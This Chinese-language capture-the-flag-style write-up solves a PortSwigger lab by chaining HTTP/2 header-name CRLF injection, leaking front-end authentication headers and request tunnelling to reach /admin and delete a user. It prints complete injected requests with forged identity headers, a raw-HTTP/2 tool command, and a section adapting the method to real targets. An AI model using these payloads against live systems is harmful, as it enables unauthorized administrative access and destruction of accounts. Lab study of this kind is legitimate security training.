# Mystery Lab 02：HTTP/2 请求隧道绕过前端访问控制（Solved）

| 项 | 内容 |
|---|---|
| 靶场 | PortSwigger Web Security Academy · Mystery challenge |
| 实例 | `0a4300b204478652803844f600210023.web-security-academy.net` |
| 目标 | 删除用户 `carlos` |
| 结果 | **Solved**（页面出现 `Congratulations` + 状态块 `Solved`） |
| 手法 | 头部名 CRLF 注入 → 泄露前端认证头 → HEAD 请求隧道直连后端 |
| 成本 | 定位后 6 个请求 |

## 一、最终利用链

### 步骤 0：先把题目问出来，别猜

实验室页面把目标藏在按钮属性里，base64 解开就是题面和官方 lab 链接：

```html
<a id=mysteryReveal
   data-hidden-objective="RGVsZXRlIHRoZSB1c2VyIDxjb2RlPmNhcmxvczwvY29kZT4u"
   data-hidden-link="aHR0cHM6Ly9wb3J0c3dpZ2dlci5uZXQv...">
```

```bash
# Delete the user <code>carlos</code>.
# .../request-smuggling/advanced/request-tunnelling/lab-...-h2-bypass-access-controls-via-request-tunnelling
```

拿到 lab 类型后，攻击面立刻从"整套 Web 漏洞"收敛到"请求隧道"。

### 步骤 1：确认头部名 CRLF 注入

```http
GET / HTTP/2
Host: <LAB>
foo: bar\r\nHost: abc: xyz
```

```
HTTP/2 504
<html><h1>Server Error: Gateway Timeout (3) connecting to abc</h1></html>
```

前端把注入的 `Host: abc` 当成路由目标去连 `abc` → **头部名里的 CRLF 原样进入了降级后的 HTTP/1.1 报文**。

### 步骤 2：泄露前端追加的认证头

```http
POST /?search=x HTTP/2
Host: <LAB>
foo: bar\r\nContent-Length: 500\r\n\r\nsearch=x: xyz
<DATA: 700 个 A>
```

注入的空行使前端自己追加的头（`Content-Length`、`X-SSL-*`、`X-FRONTEND-KEY`）落到 POST body 里，被搜索功能原样反射：

```
0 search results for 'x: xyz
 Content-Length: 700
 X-SSL-VERIFIED: 0
 X-SSL-CLIENT-CN: null
 X-FRONTEND-KEY: 4772977875788997
 ...
 AAAAAAAA...'
```

后端用这三个头判断"客户端证书认证"的身份，而它们来自前端追加 —— 前端可信，后端也信。

### 步骤 3：把 `/admin` 塞进隧道

```http
HEAD /login HTTP/2
Host: <LAB>
foo: bar\r\n\r\nGET /admin HTTP/1.1\r\nX-SSL-VERIFIED: 1\r\nX-SSL-CLIENT-CN: administrator\r\nX-FRONTEND-KEY: <FRONTEND_KEY>\r\n\r\n: xyz
```

外层只回了 4093 字节，但里面是**后端原始响应**：

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 4035

<!DOCTYPE html> ... <td>wiener</td> ... <td>carlos</td> ... /admin/delete?username=...
```

前端对 `/admin` 的 401 限制被完全绕过：限制只作用在外层请求行（`HEAD /login`）。

### 步骤 4：删人

内层请求换成 `GET /admin/delete?username=carlos HTTP/1.1`，其余不变：

```
HTTP/2 500  <h1>Server Error: Received only 372 of expected 4093 bytes of data</h1>
```

外层报错是**预期行为**（隧道响应 372 字节，填不满 `/login` 的 4093），后端早已执行删除。重新读页面 → `Solved`。

## 二、为什么这个洞成立

| 环节 | 机制 |
|---|---|
| 前端 h2、后端 h1.1 | 前端要把 h2 请求重写成 HTTP/1.1，重写时只拼 `name: value`，不校验 name 里的控制字符 |
| h2 没有"报文长度"概念 | body 由 DATA 帧承载，前端全量转发；后端只按自己看到的 `Content-Length` 读 body，剩余字节成了**下一条请求** |
| 前端不复用后端连接 | 经典 CL.TE / TE.CL / 响应队列投毒全部失效（实测第二个 stream 拿到的是自己的 200，不是脏响应） |
| 为什么用 HEAD | HEAD 响应无 body 但有 `Content-Length`；前端按这个 CL 去 socket 上读 body，读到的恰好是隧道里那条请求的响应 → 隧道的响应被"顺路"带回外层 stream |

隧道能否读全，取决于两个长度：

```
外层资源 Content-Length  ≤  隧道响应的字节数   → 能读到完整的隧道响应
外层资源 Content-Length  >  隧道响应的字节数   → 前端报 Received only X of expected Y
```

所以读 `/admin`（4035 字节）要挑一个比它小的外层资源；实测 `/login` 的 4093 偏大，只读到 4093 字节（够看到用户表）。

## 三、证据

| 编号 | 内容 | 获取方式 |
|---|---|---|
| E1 | 题面与 lab 类型 | 首页 `data-hidden-objective` / `data-hidden-link` base64 解码 |
| E2 | 头部名 CRLF 生效 | `foo: bar\r\nHost: abc` → `504 ... connecting to abc` |
| E3 | 前端认证头泄露 | 步骤 2 反射出 `X-SSL-VERIFIED: 0`、`X-SSL-CLIENT-CN: null`、`X-FRONTEND-KEY: 4772977875788997` |
| E4 | 隧道读出后台 | 外层 200 / 4093 字节，内含 `HTTP/1.1 200 OK` + `Content-Length: 4035` + 用户表 |
| E5 | 删除执行 | 外层 500 `Received only 372 of expected 4093 bytes`，随后状态 `Solved` |
| E6 | 状态页 | `runs/_data/solved_home.html`，`widgetcontainer-lab-status` 为 `Solved`，含 `Congratulations` |

证据文件：`runs/_data/h2_leak.py`、`h2_tunnel_admin.py`、`h2_tunnel_delete.py`、`tunnel_admin.txt`、`leak.html`、`solved_home.html`。

## 四、负结果（这一轮真正花时间的地方）

| 尝试 | 结果 | 结论 |
|---|---|---|
| 头名注入完整 `GET /admin`（不带 Host / 不伪造头） | `400 {"error":"Invalid request"}` | 注入生效，但后端拒绝 —— 缺认证头，不是注入失败 |
| 头**值**注入 CRLF | `RST_STREAM(1)` | 前端 h2 栈直接判协议错误，值这条路封死 |
| `cookie` 值注入 | 200 首页 | cookie 被重写或丢弃 |
| `transfer-encoding: chunked` | 200 首页 | 前端忽略，不是 h2.TE |
| `content-length: 5` 谎报 | 200 首页 | 前端按 DATA 帧算长度，不是 h2.CL |
| `:method CONNECT` | `RST_STREAM(1)` | 没有 CONNECT 隧道 |
| 注入后在**同一连接**发第二个 stream | 正常 200 | 前端不复用后端连接，响应不串（与官方说明一致） |

**负结果的价值**：逐条排掉"值注入 / h2.TE / h2.CL / CONNECT / 连接复用投毒"，剩下的唯一通路就是"头名注入 + 隧道"，第 3 步一次命中。

## 五、可迁移到真实目标的判定流程

```
① 前端是否是 h2、后端是否 h1.1
   curl --http2 -I https://TARGET/   → ALPN h2；看响应头 Server / Via 差异
② 头名能否注入：foo: bar\r\nHost: <随机值>
   504/502 且报错里出现你的随机主机名 → 注入生效
   400 / RST_STREAM → 该前端做了校验，换值注入或放弃
③ 有没有回显面能读回前端追加的头
   搜索/错误页/重定向 Location 反射 body 或 header → 用 CL 截断把前端头挤进 body
④ 认证是否靠前端追加头（X-SSL-*、X-Forwarded-*、X-User、X-FRONTEND-KEY）
   拿到头名和格式后，伪造值 + 隧道内层请求打后台
⑤ 隧道读回：外层用 HEAD + 一个比隧道响应更短的资源
```

真实环境里第 ④ 步通常就是 **mTLS / SSO 网关把身份放在 `X-SSL-CLIENT-CN`、`X-Authenticated-User`、`X-Forwarded-User` 这类头里**，而后端不做二次校验 —— 这与"前端访问控制"是同一个失效模式，只是注入点从 lab 的头部名换成了任何能写原始头的地方（h2 客户端、HTTP/2 代理、请求走私）。

## 六、工具

`tools/h2raw.py`：手搓 HTTP/2 帧 + 直接 HPACK 编码，绕过 hyper-h2 的头部校验（hyper-h2 会拒 `transfer-encoding`，也会拒绝部分非法头名）。

```bash
py tools/h2raw.py --host <LAB> --proxy 127.0.0.1:7890 \
   --method HEAD --path /login \
   --rawname 'foo: bar\r\n\r\nGET /admin HTTP/1.1\r\nX-SSL-VERIFIED: 1\r\nX-SSL-CLIENT-CN: administrator\r\nX-FRONTEND-KEY: KEY\r\n\r\n' \
   --rawvalue xyz
```

`--rawname` 与 `--header` 的区别很重要：`--header 'name: value'` 在第一个冒号处分段，CRLF 会落进**值**里（值注入 → 前端 `RST_STREAM`）；`--rawname` 把整串当**头名**，CRLF 才留在名字里。

| 能力 | 说明 |
|---|---|
| `send(sid, headers, body)` | 任意头名/头值字节（含 CRLF、重复伪头、乱序伪头），DATA 帧自行控制 |
| `pump(seconds, until_streams)` | 按 stream 收集状态/头/body，处理 CONTINUATION、SETTINGS/PING ACK、GOAWAY |
| `--seq 'GET /;;GET /admin'` | 同一连接多 stream，用于验证后端连接是否复用（脏响应会不会串到下一个 stream） |

依赖：`hpack`（唯一第三方依赖，SPEC 里的"零依赖"对它是例外，因为标准库没有 HPACK）。

## 七、教训

1. **先读题目元数据**。前面的 `m2_*` 十几轮 XSS / SQLi / 登录爆破 / 路径扫描全是无靶心试射；`data-hidden-objective` 一解就把范围从"全部漏洞类型"缩到"请求隧道"，定位成本 1 个请求。
2. **别打第一条 delete 链接**。隧道响应被 4093 字节截断，第一行用户是 `wiener`，我第一次就把 wiener 删了；正确做法是先读全用户表或直接构造 `username=carlos`。
3. **外层 500 ≠ 失败**。隧道动作在后端已经执行，前端只是因为读不满 CL 而报错；判定要看后端状态，不看外层状态码。
4. **负结果要落表**。这轮的五个负结果（值注入 RST、TE/CL 无效、CONNECT RST、连接不复用）直接决定了后面的方向，比"再试一个 payload"有效得多。
